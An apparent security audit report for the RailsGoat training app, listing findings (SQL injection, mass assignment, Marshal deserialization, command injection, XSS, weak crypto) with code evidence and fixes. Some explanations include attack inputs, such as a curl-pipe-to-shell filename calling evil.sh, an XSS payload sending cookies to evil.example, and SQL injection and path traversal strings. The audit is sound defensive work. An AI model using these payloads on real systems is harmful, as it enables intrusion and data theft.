
## Dockerfile

### [LOW] Container runs as root user
- **File**: `Dockerfile:1-9`
- **CWE**: CWE-250 (Execution with Unnecessary Privileges)
- **Evidence**:
```
FROM --platform=linux/amd64 ruby:3.4.1
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
RUN mkdir /myapp
WORKDIR /myapp
ADD Gemfile /myapp/Gemfile
ADD Gemfile.lock /myapp/Gemfile.lock
RUN gem install bundler
RUN bundle install
ADD . /myapp
```
- **Explanation**: The Dockerfile never declares a `USER` directive, so the application container runs as `root` by default. If an attacker achieves remote code execution through the Rails application (e.g., via a deserialization flaw or dependency compromise), they obtain root privileges inside the container, which facilitates container escape, tampering with the filesystem, and lateral movement to other workloads on the host (especially if no user namespace remapping or rootless runtime is in place). Add a non-root user (e.g., `RUN adduser --disabled-password app && chown -R app /myapp` and `USER app`).

## app/controllers/admin_controller.rb

### [CRITICAL] Mass Assignment allowing privilege escalation to admin
- **File**: `app/controllers/admin_controller.rb:39-45`
- **CWE**: CWE-915
- **Evidence**:
```ruby
user_params = params[:user].to_unsafe_h if params[:user].respond_to?(:to_unsafe_h)
user_params ||= params[:user]

# Filter out password fields if blank to avoid validation errors
filtered_params = user_params.reject { |k, v| (k == "password" || k == "password_confirmation") && v.blank? }

user.update(filtered_params)
```
- **Explanation**: The controller explicitly bypasses strong parameters via `to_unsafe_h` and passes the raw `params[:user]` hash to `user.update`. An attacker (or any user who can reach this endpoint) can supply arbitrary attributes in the request — including `admin=true` — to promote any account to administrator, or set other sensitive attributes (e.g., password fields, email of another user). This is a direct privilege-escalation vector.

### [HIGH] Broken access control — authorization skipped when `admin_id` is "1"
- **File**: `app/controllers/admin_controller.rb:3` and `app/controllers/admin_controller.rb:75-77`
- **CWE**: CWE-862
- **Evidence**:
```ruby
before_action :administrative, if: :admin_param, except: [:get_user]
...
def admin_param
  params[:admin_id] != "1"
end
```
- **Explanation**: The `administrative` authorization check is conditionally applied based on the attacker-controlled `params[:admin_id]`. By simply passing `admin_id=1` in the request, `admin_param` returns `false` and the `administrative` before_action is skipped entirely, allowing unauthenticated/unprivileged users to invoke privileged actions such as `update_user` and `delete_user` (e.g., `POST /admin/update_user?admin_id=1` with `user[admin]=true`, or deleting arbitrary users). Authorization must never depend on user-supplied input.

### [HIGH] SQL Injection via attacker-controlled column list in analytics
- **File**: `app/controllers/admin_controller.rb:13` and `app/controllers/admin_controller.rb:17`
- **CWE**: CWE-89
- **Evidence**:
```ruby
fields = custom_fields.join(",")
...
@analytics = Analytics.hits_by_ip(params[:ip], fields)
```
- **Explanation**: `custom_fields` returns the raw keys of `params[:field]` (`params.require(:field).keys`), which are fully attacker-controlled. The joined string is passed as the `fields` argument to `Analytics.hits_by_ip`, where it is interpolated into the SELECT column list (e.g., `Analytics.select(fields)`). An attacker can inject arbitrary SQL through a crafted parameter key, e.g. `field[*]=* FROM users;--`, leading to data exfiltration or database manipulation.

### [MEDIUM] Unauthenticated access to `get_user` action exposing user data
- **File**: `app/controllers/admin_controller.rb:3` and `app/controllers/admin_controller.rb:27-31`
- **CWE**: CWE-862
- **Evidence**:
```ruby
before_action :administrative, if: :admin_param, except: [:get_user]
...
def get_user
  @user = User.find_by_id(params[:admin_id].to_s)
```
- **Explanation**: The `get_user` action is explicitly excluded (`except: [:get_user]`) from the `administrative` authorization check, and no other authorization is performed in the action. Any unauthenticated or non-privileged user can request `GET /admin/get_user?admin_id=<n>` and retrieve details of any user record (including the `@admin_select` admin flag), enabling user enumeration and information disclosure that aids further attacks.

## app/controllers/api/v1/mobile_controller.rb

### [HIGH] Authentication bypass via skipped authentication filter
- **File**: `app/controllers/api/v1/mobile_controller.rb:3`
- **CWE**: CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```
skip_before_action :authenticated
```
- **Explanation**: The controller unconditionally skips the global `authenticated` before_action for every action. Any unauthenticated attacker can invoke `show` and `index` directly (e.g., `GET /api/v1/mobile/show?class=User&id=1`) without any session or token. The `mobile_request?` before_action does not mitigate this: it only returns a boolean and never renders or redirects, so it enforces nothing. All endpoints in this controller are effectively public.

### [CRITICAL] Unsafe reflection with user-controlled class name leading to arbitrary data exposure (IDOR)
- **File**: `app/controllers/api/v1/mobile_controller.rb:10` (also line 17)
- **CWE**: CWE-470 (Use of Externally-Controlled Input to Select Classes or Code, 'Unsafe Reflection') / CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```
model = params[:class].classify.constantize
respond_with model.find(params[:id]).to_json
```
- **Explanation**: `params[:class]` is fully attacker-controlled and passed to `constantize`, instantiating any constant in the application (e.g., `class=User`, `class=AdminUser`, `class=Setting`). Combined with the missing authentication (line 3), an unauthenticated attacker can dump arbitrary database records: `GET /api/v1/mobile/index?class=User` serializes and returns every user record (`model.all.to_json`), including password digests, tokens, and any other columns, bypassing all authorization. In `show`, `model.find(params[:id])` allows fetching any record by ID across any model. Additionally, constantizing arbitrary user input can raise `NameError`/`LoadError` or trigger dangerous initializers on unexpected classes. Impact: mass data breach of all application data and potential denial of service.

## app/controllers/application_controller.rb

### [HIGH] CSRF protection globally disabled
- **File**: `app/controllers/application_controller.rb`:9
- **CWE**: CWE-352
- **Evidence**:
```
  # Prevent CSRF attacks by raising an exception.
  # For APIs, you may want to use :null_session instead.
  #protect_from_forgery with: :exception
```
- **Explanation**: The `protect_from_forgery` call is commented out, so no CSRF token verification is performed for any controller inheriting from `ApplicationController`. An attacker can craft a malicious page that submits forms or issues requests to state-changing endpoints (e.g., fund transfers, profile/email changes, admin actions) on behalf of an authenticated victim, and the request will be processed with the victim's session cookie. Impact includes unauthorized state changes and account takeover actions.

### [HIGH] Broken access control: `administrative` filter does not halt request execution
- **File**: `app/controllers/application_controller.rb`:34-38
- **CWE**: CWE-862
- **Evidence**:
```
  def administrative
    if !is_admin?
     redirect_to root_url
   end
  end
```
- **Explanation**: In Rails, `redirect_to` inside a `before_action` does not stop the request; the action body still executes unless the filter returns false or calls `render`/`redirect_to and return`. Since this filter neither renders nor halts, a non-admin user who directly requests an admin-only endpoint will be redirected, but the privileged action still runs server-side (records created/updated/destroyed, sensitive data computed). This is a classic authorization bypass exploitable by any authenticated non-admin.

### [MEDIUM] No-op "sanitizer" allows CSS injection / XSS
- **File**: `app/controllers/application_controller.rb`:58-60
- **CWE**: CWE-79
- **Evidence**:
```
  def sanitize_font(css)
    css
  end
```
- **Explanation**: `sanitize_font` is exposed as a helper and returns its input completely unmodified, providing a false sense of sanitization. Any view or stored value passed through it (e.g., user-controlled "font" or style attributes rendered with `sanitize_font(...)` or `sanitize_font(...).html_safe`) will be emitted raw, allowing an attacker to inject CSS/HTML such as `expression()`, `url(javascript:...)`, or style-based exfiltration payloads, leading to XSS or data exfiltration from the page.

### [LOW] Session/auth-token lookup without token integrity or expiry handling
- **File**: `app/controllers/application_controller.rb`:18-23
- **CWE**: CWE-613
- **Evidence**:
```
    User.find_by(auth_token: cookies[:auth_token].to_s) ||
    User.find_by(id: session[:user_id].to_s)
```
- **Explanation**: Authentication accepts a long-lived `auth_token` stored directly in a plain cookie with no expiry, rotation on use, or scoping shown. If the token leaks (e.g., via Referer/URL, XSS given the no-op sanitizer above, or logs), it grants permanent account access until manually changed, and there is no mechanism invalidating it on logout unless explicitly reset. Combined with the disabled CSRF protection and the ineffective sanitizer, cookie-based token theft becomes a realistic attack path.

## app/controllers/benefit_forms_controller.rb

### [CRITICAL] Arbitrary file read via path traversal in `download`
- **File**: `app/controllers/benefit_forms_controller.rb:11-13`
- **CWE**: CWE-22 (also CWE-470)
- **Evidence**:
```ruby
path = params[:name]
file = params[:type].constantize.new(path)
send_file file, disposition: "attachment"
```
- **Explanation**: The `name` parameter is passed unsanitized to `send_file`. An attacker can supply a relative path such as `../../config/database.yml` (or an absolute path like `/etc/passwd`) to read arbitrary files from the server, including application secrets, database credentials, and source code. There is no validation restricting the path to the intended upload directory. Additionally, `params[:type].constantize` instantiates an arbitrary class chosen by the attacker (CWE-470), which can be abused to invoke unintended constructors on any constant in the application (e.g., `File`, `Kernel`), compounding the impact up to potential code execution depending on available classes.

### [HIGH] Unsafe constantization of user-controlled class name
- **File**: `app/controllers/benefit_forms_controller.rb:12`
- **CWE**: CWE-470
- **Evidence**:
```ruby
file = params[:type].constantize.new(path)
```
- **Explanation**: `constantize` resolves any class name supplied by the user. An attacker can instantiate arbitrary classes with attacker-controlled constructor arguments, which is a well-known code-execution vector in Rails (e.g., instantiating classes whose initializers perform dangerous operations, or gadget classes like `ERB`/`Proc`-style objects depending on the app's dependency tree). Even without full RCE, it allows invoking unintended application code paths and can be chained with the path traversal above. The class list should be a strict allowlist.

### [MEDIUM] Uploaded files stored in publicly served directory without access control
- **File**: `app/controllers/benefit_forms_controller.rb:70-71` (and `app/controllers/benefit_forms_controller.rb:58`)
- **CWE**: CWE-538 / CWE-749
- **Evidence**:
```ruby
data_path = Rails.root.join("public", "data")
@uploaded_files = Dir.glob("#{data_path}/*").reject { |f| File.directory?(f) || File.basename(f) == '.gitkeep' }.map do |file|
```
- **Explanation**: Files are saved (via `Benefits.save`) into `public/data`, which Rails serves statically without any authentication or authorization check. Any unauthenticated user who can guess or enumerate the file name (e.g., original filename `benefits.pdf` → `/data/benefits.pdf`) can download other users' benefit documents — sensitive personal/HR data — bypassing the controller's access control entirely. Files should be stored outside `public/` and served through an authenticated controller.

## app/controllers/password_resets_controller.rb

### [CRITICAL] Insecure deserialization of user-controlled input via Marshal.load
- **File**: `app/controllers/password_resets_controller.rb:6`
- **CWE**: CWE-502
- **Evidence**:
```ruby
user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?
```
- **Explanation**: The `params[:user]` value is fully attacker-controlled and passed directly to `Marshal.load`. Ruby's `Marshal` deserialization can instantiate arbitrary objects and trigger `*_inspect`/`s`etters during loading, which is well known to enable remote code execution via gadget chains (e.g., ERB/`ERB#result`, `Kernel#system` gadgets in common gems). An attacker can craft a malicious serialized payload (Base64-encoded), send it as the `user` parameter to `reset_password`, and achieve unauthenticated RCE on the server. Even without a gadget chain, an attacker can deserialize a `User` object with an arbitrary `id`, reset that user's password, and take over any account (broken access control).

### [CRITICAL] Predictable password reset token (unsalted MD5 of user id and email)
- **File**: `app/controllers/password_resets_controller.rb:47-50`
- **CWE**: CWE-640
- **Evidence**:
```ruby
def generate_token(id, email)
  hash = Digest::MD5.hexdigest(email)
  "#{id}-#{hash}"
end
```
- **Explanation**: The reset token is nothing more than the user's sequential database id concatenated with an unsalted MD5 hash of the user's email address. Both components are guessable or publicly known (email addresses are not secrets, and ids are typically sequential/enumerable). An attacker can compute the valid reset token for any victim offline without ever seeing the email, then call `confirm_token` with the forged token and reset the victim's password. This completely defeats the password reset flow and allows unauthenticated account takeover of any user. Additionally, the token never expires and is not stored server-side, so it remains valid indefinitely. A secure implementation should use a cryptographically random token (e.g., `SecureRandom.hex(32)`), store only its hash server-side, and enforce expiration.

### [HIGH] Reflected XSS via `html_safe` on user-supplied email parameter
- **File**: `app/controllers/password_resets_controller.rb:36`
- **CWE**: CWE-79
- **Evidence**:
```ruby
flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
```
- **Explanation**: The attacker-controlled `params[:email]` is interpolated into the flash message and explicitly marked `html_safe`, bypassing Rails' output escaping when the flash is rendered. An attacker can craft a link such as `/password_resets/send_forgot_password?email=<script>...</script>&...` (with a non-existent email so the failure branch is taken) and send it to a victim; the injected JavaScript executes in the victim's browser, enabling session hijacking, credential theft, or phishing.

### [MEDIUM] User account enumeration in password reset flow
- **File**: `app/controllers/password_resets_controller.rb:30-37`
- **CWE**: CWE-204
- **Evidence**:
```ruby
if @user && password_reset_mailer(@user)
  flash[:success] = "Password reset email sent to #{params[:email]}"
  redirect_to :login
else
  flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
end
```
- **Explanation**: The response differs depending on whether the submitted email address exists in the database: registered users get a success message while unregistered addresses get an error. An attacker can script requests against this endpoint to enumerate valid user email addresses, which feeds into credential stuffing, targeted phishing, and the predictable-token attack above (knowing a valid email is enough to forge a reset token). The endpoint should return a generic response regardless of account existence.

## app/controllers/pay_controller.rb

### [HIGH] Insecure Direct Object Reference in destroy — no ownership check
- **File**: `app/controllers/pay_controller.rb:28-30`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```
def destroy
  pay = Pay.find_by_id(params[:id])
  if pay.present? and pay.destroy
```
- **Explanation**: The record is looked up solely by the attacker-supplied `params[:id]` and deleted without verifying that it belongs to `current_user`. Any authenticated user can delete any other user's direct-deposit/pay record by iterating over IDs (e.g., `DELETE /pay/123`). This is broken access control with direct financial-data impact.

### [HIGH] Decryption oracle — arbitrary ciphertext decrypted and returned without authorization
- **File**: `app/controllers/pay_controller.rb:38-42`
- **CWE**: CWE-639 / CWE-200 (Exposure of Sensitive Information)
- **Evidence**:
```
def decrypted_bank_acct_num
  decrypted = Encryption.decrypt_sensitive_value(params[:value_to_decrypt])
  respond_to do |format|
    format.json { render json: {account_num: decrypted || "No Data" } }
  end
end
```
- **Explanation**: This endpoint decrypts any attacker-supplied ciphertext value and returns the plaintext, with no verification of ownership and (apparently) no restriction on which ciphertext may be passed. If an attacker can obtain encrypted values of other users (e.g., via another injection flaw, logs, backups, or the `show` endpoint leaking `as_json` output containing encrypted fields), they can submit them here to recover other users' bank account numbers. A decryption endpoint must be scoped to records owned by the current user and never accept raw ciphertext from the client.

### [MEDIUM] Sensitive financial data returned unfiltered via as_json
- **File**: `app/controllers/pay_controller.rb:22-25`
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```
format.json { render json: {user: current_user.pay.as_json} }
```
- **Explanation**: The full `Pay` model serialization is returned with no attribute allowlist. Depending on the model, this can expose internal fields (e.g., encrypted blobs, timestamps, internal IDs, or even plaintext bank fields if any column is stored unencrypted) and provides the encrypted bank-account ciphertext that can be fed into the decryption oracle above. Sensitive financial attributes should be explicitly filtered from API responses.

## app/controllers/sessions_controller.rb

### [MEDIUM] Open Redirect via `url` Parameter
- **File**: `app/controllers/sessions_controller.rb:12` (and `:26`)
- **CWE**: CWE-601
- **Evidence**:
```ruby
path = params[:url].present? ? params[:url] : home_dashboard_index_path
...
redirect_to path
```
- **Explanation**: The `url` parameter is taken directly from user input and passed to `redirect_to` after successful login without validating that it is a relative, same-site path. An attacker can craft a phishing link such as `https://victim-app.com/login?url=https://evil.example.com/phish` (also reachable via the `new` action, which stores `params[:url]` for the same flow). Because the redirect happens only after the user authenticates, the victim has no indication anything is wrong — they log in on the legitimate site and are silently forwarded to the attacker-controlled page, enabling convincing phishing campaigns (e.g., "re-enter your credentials" pages) that inherit the trust of the real domain. The fix is to validate the value against a whitelist of local paths (e.g., `path.start_with?("/") && !path.start_with?("//")`) or use `url_for`/`only_path: true` semantics.

## app/controllers/tutorials_controller.rb

### [HIGH] ReDoS via attacker-controlled regex with nested quantifiers (username validation)
- **File**: `app/controllers/tutorials_controller.rb:57`
- **CWE**: CWE-1333
- **Evidence**:
```
  username_pattern = /^(a+)+$/

  begin
    start_time = Time.now
    is_valid = username =~ username_pattern
```
- **Explanation**: The `username` parameter comes straight from `params[:username]` and is matched against `/^(a+)+$/`, the canonical catastrophic-backtracking pattern. An attacker sends a payload like `aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaab` (many `a`s followed by a non-matching character), forcing the regex engine into exponential backtracking. Although Rails 8's default `Regexp.timeout = 1` converts an infinite hang into a `Regexp::TimeoutError`, each request still burns ~1 second of CPU per worker. Because the controller skips authentication (`skip_before_action :authenticated` on line 4), an unauthenticated attacker can issue many parallel requests (e.g., a simple loop of curl commands) and exhaust all server workers/threads, causing a full denial of service for legitimate users.

### [HIGH] ReDoS via attacker-controlled email validation regex
- **File**: `app/controllers/tutorials_controller.rb:23`
- **CWE**: CWE-1333
- **Evidence**:
```
  email_pattern = /^([a-zA-Z0-9_\-\.]+)@((\[[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}\.)|(([a-zA-Z0-9\-]+\.)+))([a-zA-Z]{2,4}|[0-9]{1,3})(\]?)$/

  begin
    start_time = Time.now
    is_valid = email =~ email_pattern
```
- **Explanation**: The unauthenticated `email` parameter is matched against a complex email regex containing alternation and overlapping quantifiers (`([a-zA-Z0-9\-]+\.)+` combined with the trailing groups), which is susceptible to catastrophic backtracking on crafted input (e.g., a long string of `a.` repetitions that fails late in the match). As with the username endpoint, `Regexp::Timeout` limits each request to ~1 second of CPU, but the endpoint is reachable without authentication (`skip_before_action :authenticated`), so an attacker can trivially amplify load and degrade or deny service by flooding the endpoint with crafted payloads. The safe alternative already exists in the same file (`URI::MailTo::EMAIL_REGEXP`, line 89) and should be used instead.

### [MEDIUM] Unauthenticated access to utility endpoints due to blanket authentication skip
- **File**: `app/controllers/tutorials_controller.rb:3-4`
- **CWE**: CWE-306
- **Evidence**:
```
  skip_before_action :has_info
  skip_before_action :authenticated
```
- **Explanation**: The `skip_before_action :authenticated` call disables the authentication filter for **every** action in this controller, not just the intended tutorial pages. This exposes `credentials`, `redos_email`, `redos_username`, `supply_chain`, and `check_dependencies` to unauthenticated users. Combined with the CPU-intensive regex endpoints above, this gives anonymous attackers a direct denial-of-service vector, and exposes internal security-configuration details (dependency posture, CDN/SRI weaknesses, file locations) that aid reconnaissance against the application.

## app/controllers/users_controller.rb

### [CRITICAL] SQL Injection in user lookup
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-89
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]
```
- **Explanation**: The `id` parameter is interpolated directly into a SQL WHERE clause without parameterization or type casting. An attacker can submit a crafted value such as `' OR '1'='1` (or via the JSON endpoint, e.g. `user[id]=' OR 1=1--`) to bypass the ID lookup entirely, returning an arbitrary user record (often the first user, typically an admin). Depending on the database, UNION-based or stacked injection may also be possible, enabling full read/write access to the database and account takeover of any user.

### [HIGH] Broken access control (IDOR) in update — any user can modify any account
- **File**: `app/controllers/users_controller.rb:26-36`
- **CWE**: CWE-639 / CWE-862
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]

if user
  user.update(user_params_without_password)
  if params[:user][:password].present? && (params[:user][:password] == params[:user][:password_confirmation])
    user.password = params[:user][:password]
  end
```
- **Explanation**: The `update` action never verifies that the target `params[:user][:id]` belongs to `current_user` and there is no authorization check. Any authenticated user can submit another user's ID and change that victim's email, name, and — critically — set a new password without knowing the current one, resulting in full account takeover of arbitrary users.

### [HIGH] Mass assignment via `permit!` allows privilege escalation at registration
- **File**: `app/controllers/users_controller.rb:49-51`
- **CWE**: CWE-915
- **Evidence**:
```ruby
def user_params
  params.require(:user).permit!
end
```
- **Explanation**: `permit!` whitelists every parameter, so during `create` an attacker can supply any attribute on the `User` model, e.g. `user[admin]=true`, and register a new account that is already an administrator (or set other sensitive attributes such as a pre-hashed password or internal flags). This bypasses the intended registration flow entirely.

### [MEDIUM] Admin attribute exposed through update parameters
- **File**: `app/controllers/users_controller.rb:54-55`
- **CWE**: CWE-915
- **Evidence**:
```ruby
def user_params_without_password
  params.require(:user).permit(:email, :admin, :first_name, :last_name)
end
```
- **Explanation**: The `:admin` attribute is explicitly permitted in the update path. Combined with the missing authorization check above, any authenticated user can escalate their own (or another account's) privileges to administrator simply by submitting `user[admin]=true` in an update request. The `:admin` attribute should never be assignable from user-controlled parameters.

## app/controllers/work_info_controller.rb

### [HIGH] Insecure Direct Object Reference — missing authorization on user_id
- **File**: `app/controllers/work_info_controller.rb:4-8`
- **CWE**: CWE-639
- **Evidence**:
```
@user = User.find_by(id: params[:user_id])
if !(@user) || @user.admin
  flash[:error] = "Sorry, no user with that user id exists"
  redirect_to home_dashboard_index_path
end
```
- **Explanation**: The controller loads the record identified by the attacker-controlled `params[:user_id]` and never verifies that it corresponds to the currently authenticated user (e.g., `current_user.id`). Any authenticated user can enumerate or guess other users' IDs and view their work information (the `index` view renders `@user`'s data), resulting in unauthorized access to other users' sensitive data. The `@user.admin` check only blocks admin accounts (and merely disguises the error message); it does not enforce object-level ownership. The fix is to authorize the record, e.g. `@user = current_user` or verify `@user.id == current_user.id` before rendering.

## app/models/benefits.rb

### [HIGH] Arbitrary file write via path traversal in uploaded filename
- **File**: `app/models/benefits.rb:6-8`
- **CWE**: CWE-22
- **Evidence**:
```ruby
full_file_name = "#{data_path}/#{file.original_filename}"
f = File.open(full_file_name, "wb+")
f.write file.read
```
- **Explanation**: `file.original_filename` is client-controlled (it comes from the multipart upload header) and is concatenated into the file path without sanitization. An attacker can supply a filename such as `../../config/initializers/evil.rb` (or `../../../home/deploy/.bashrc`) to write arbitrary files anywhere the application user has permissions. Writing into `config/initializers/`, `app/`, or overwriting critical files leads directly to remote code execution on the next request/restart. Additionally, files are stored under `public/`, so uploaded content is directly web-accessible.

### [CRITICAL] OS command injection via `system()` with unsanitized filename
- **File**: `app/models/benefits.rb:15`
- **CWE**: CWE-78
- **Evidence**:
```ruby
silence_streams(STDERR) { system("cp #{full_file_name} #{data_path}/bak#{Time.zone.now.to_i}_#{file.original_filename}") }
```
- **Explanation**: The filename is interpolated into a shell command string. When `system` is given a single string, it is executed via `/bin/sh`, so shell metacharacters in `original_filename` are interpreted. An attacker who can trigger `save` with `backup == "true"` and a filename like `x; curl http://evil.sh/p.sh | sh; #` (or `$(reverseshell)`) achieves arbitrary command execution as the application user. Even without the backup flag, the path traversal above lets an attacker place a file whose name is later injected here. Use `system("cp", src, dst)` or `FileUtils.cp` with sanitized filenames instead.

_No other vulnerabilities found._

## app/models/user.rb

### [HIGH] Passwords hashed with unsalted MD5
- **File**: `app/models/user.rb:55` (and `:45`)
- **CWE**: CWE-328 (Use of Weak Hash) / CWE-916 (Inadequate Password Hashing)
- **Evidence**:
```
def hash_password
  if will_save_change_to_password?
    self.password = Digest::MD5.hexdigest(self.password)
  end
end
```
- **Explanation**: User passwords are stored as unsalted MD5 digests. MD5 is computationally trivial to brute-force; with no salt, identical passwords produce identical hashes and precomputed rainbow tables for MD5 are widely available. An attacker who obtains the password column (via SQL injection, backup leak, etc.) can recover a large fraction of user passwords within minutes, leading to full account takeover. A slow, salted KDF such as bcrypt, scrypt, or Argon2 should be used instead.

### [MEDIUM] Authentication token is a deterministic function of the user ID
- **File**: `app/models/user.rb:61`
- **CWE**: CWE-330 (Use of Insufficiently Random Values)
- **Evidence**:
```
def generate_token(column)
  loop do
    self[column] = Encryption.encrypt_sensitive_value(self.id)
    break unless User.exists?(column => self[column])
  end
```
- **Explanation**: The `auth_token` (used for authentication/remember-me) is generated by encrypting the user's sequential `id` rather than using a cryptographically random value. The token space is limited to the number of user IDs, and if the encryption uses a static key/IV (typical for such a helper), the mapping is deterministic — an attacker who recovers one (id, token) pair can derive tokens for other users, or brute-force the small ID space. This enables session/remember-token forgery and account takeover. Tokens should be generated with `SecureRandom.hex` or `has_secure_token`.

### [LOW] Weak minimum password length
- **File**: `app/models/user.rb:7`
- **CWE**: CWE-521 (Weak Password Requirements)
- **Evidence**:
```
length: {within: 6..40},
```
- **Explanation**: Passwords as short as 6 characters are accepted, which combined with the fast MD5 hashing above makes offline cracking substantially easier. Modern guidance requires a minimum of 8–12 characters. (Impact is amplified by the MD5 finding.)

## app/models/work_info.rb

### [HIGH] Sensitive data (SSN) stored in plaintext — encryption disabled
- **File**: `app/models/work_info.rb:5`
- **CWE**: CWE-312
- **Evidence**:
```
   5  #before_save :encrypt_ssn
```
- **Explanation**: The `before_save` callback that encrypts the SSN is commented out, so `encrypt_ssn` is never invoked on save. Any SSN assigned to `self.SSN` is persisted to the database in cleartext (line 18 of `encrypt_ssn`, which would have nulled it, never runs). An attacker who gains read access to the database — via SQL injection elsewhere, a leaked backup, or compromised DB credentials — obtains every user's full SSN directly. The `decrypt_ssn` path is also effectively dead code for records saved with this callback disabled.

### [MEDIUM] Hardcoded, application-wide static encryption key
- **File**: `app/models/work_info.rb:29-32`
- **CWE**: CWE-321
- **Evidence**:
```
  def key
    raise "Key Missing" unless KEY.present?
    KEY
  end
```
- **Explanation**: The encryption key is a single constant (`KEY`, typically defined in a config/secrets file and shipped with the source) shared by every record and every user, rather than a per-user key derived and stored securely. Anyone with access to the source code, the repository, a CI artifact, or the deployed application configuration can decrypt `encrypted_ssn` for all users. There is also no key rotation possible without re-encrypting the entire dataset, since the same static key protects everything.

### [MEDIUM] Use of unauthenticated AES-CBC for sensitive data encryption
- **File**: `app/models/work_info.rb:22-26` (and `39-41`)
- **CWE**: CWE-327
- **Evidence**:
```
  def decrypt_ssn
    aes = OpenSSL::Cipher.new(cipher_type)
    aes.decrypt
    aes.key = key[0..31]
    aes.iv = iv if iv != nil
    aes.update(self.encrypted_ssn) + aes.final
  end

  def cipher_type
    "aes-256-cbc"
  end
```
- **Explanation**: The SSN is encrypted with AES-256-CBC and no message authentication code (no HMAC, no AEAD mode such as AES-GCM). CBC ciphertext is malleable: an attacker with write access to the `encrypted_ssn` column (e.g., via a secondary SQL injection) can perform bit-flipping attacks to alter decrypted plaintext in predictable positions, and decryption failures leak padding-oracle information that can enable plaintext recovery. Confidentiality-only CBC without integrity protection is insufficient for protecting stored credentials/PII; an authenticated mode (GCM) or encrypt-then-MAC should be used.

## app/views/layouts/shared/_header.html.erb

### [HIGH] Stored XSS via `html_safe` on user-controlled first name
- **File**: `app/views/layouts/shared/_header.html.erb:47`
- **CWE**: CWE-79
- **Evidence**:
```
<span class="text-dark"><%= current_user.first_name.html_safe %></span>
```
- **Explanation**: `first_name` is user-supplied data (set at registration or via account settings). Calling `html_safe` marks it as trusted, bypassing Rails' output escaping, so any HTML/JavaScript in the value is rendered in every page that includes this header — i.e., on every page an authenticated user visits. A user who registers (or updates their profile) with a first name such as `<script>fetch('https://evil.example/?c='+document.cookie)</script>` or `<img src=x onerror="...">` achieves stored XSS. Since the payload executes in the victim's browser within the application's origin, an attacker can hijack sessions, steal data, or perform actions on behalf of any user viewing the header. The fix is to remove `html_safe` and let ERB escape the value (or sanitize with an allowlist if raw HTML is truly required).

## app/views/sessions/new.html.erb

### [HIGH] DOM-based XSS via location.hash written with document.write
- **File**: `app/views/sessions/new.html.erb:89`
- **CWE**: CWE-79
- **Evidence**:
```javascript
var hashParam = location.hash.split("#")[1];
if (hashParam) {
  var paramName = hashParam.split('=')[0];
  var paramValue = decodeURIComponent(hashParam.split('=')[1]);
  // VULNERABLE: Directly writing user input to DOM
  document.write("<div class='alert alert-info mt-3'>" + paramValue + "</div>");
}
```
- **Explanation**: The fragment portion of the URL (`location.hash`) is never sent to the server, so it is entirely attacker-controlled and bypasses any server-side filtering. The script decodes it and injects it into the page via `document.write()` with no sanitization or escaping. An attacker can craft a link such as `https://<site>/sessions/new#lang=<img src=x onerror=alert(document.cookie)>` (or any script payload) and send it to a victim. Because the payload lives in the URL fragment, it is not logged by the server and can even be delivered via a redirect chain. When the victim opens the link on the login page, the injected script executes in the application's origin, allowing session/cookie theft, credential harvesting via a fake login overlay, or keylogging. `document.write` also injects into the live DOM during parse, making exploitation reliable across browsers.

## config/initializers/constants.rb

### [HIGH] Hardcoded cryptographic salt in source code
- **File**: `config/initializers/constants.rb:2`
- **CWE**: CWE-798
- **Evidence**:
```
ACCESS_TOKEN_SALT = "S4828341189aefiasd#ASDF"
```
- **Explanation**: The salt used to derive/generate access tokens is hardcoded in the repository. Anyone with access to the source code (public repo, leaked credentials, CI logs, packaged artifacts) learns this value, allowing them to forge or predict access tokens offline. Salts intended to be unique per user/secret must be randomly generated per use or stored in a secrets manager, not committed to source control.

### [HIGH] Hardcoded static IV for encryption
- **File**: `config/initializers/constants.rb:4`
- **CWE**: CWE-329
- **Evidence**:
```
RG_IV = "PPKLKAJDKGHALDJL482823458028"
```
- **Explanation**: A fixed initialization vector is defined as a constant and committed to the repository. Reusing a static IV across encryptions (e.g., with AES-CBC or AES-CFB) breaks semantic security: identical plaintexts produce identical ciphertexts, and the fixed IV enables ciphertext manipulation attacks such as bit-flipping to alter decrypted values (e.g., tampering with encrypted user IDs or roles). Additionally, the IV value itself is 27 characters, which does not match the 16-byte block size expected by AES, suggesting it is also misused (e.g., truncated or padded improperly). IVs must be randomly generated per encryption operation and, where needed, stored alongside the ciphertext.

## config/initializers/key.rb

### [LOW] Hardcoded cryptographic key in source code
- **File**: `config/initializers/key.rb:16`
- **CWE**: CWE-321
- **Evidence**:
```
else
  KEY = "123456789101112123456789101112123456789101112"
end
```
- **Explanation**: A cryptographic key is hardcoded directly in the source repository and used whenever `Rails.env.production?` is false (development, test, staging-like deployments). Any attacker who obtains the source (public repo, leaked code, CI artifacts) knows the key and can forge or decrypt whatever data it protects (e.g., signed tokens, encrypted values) in any non-production environment that shares this key. Additionally, because the production branch is empty, any deployment where `RAILS_ENV` is misconfigured (or where this constant is referenced before an environment-specific key is loaded) will either raise `NameError` or fall back to this known key. The key should be supplied via environment variables or Rails encrypted credentials, and the constant should be defined consistently across all environments.

## config/initializers/session_store.rb

### [HIGH] Session cookie readable by JavaScript (`httponly: false`)
- **File**: `config/initializers/session_store.rb:4`
- **CWE**: CWE-1004 (Sensitive Cookie Information Without 'HttpOnly' Flag)
- **Evidence**:
```
Railsgoat::Application.config.session_store :cookie_store, key: "_railsgoat_session", httponly: false
```
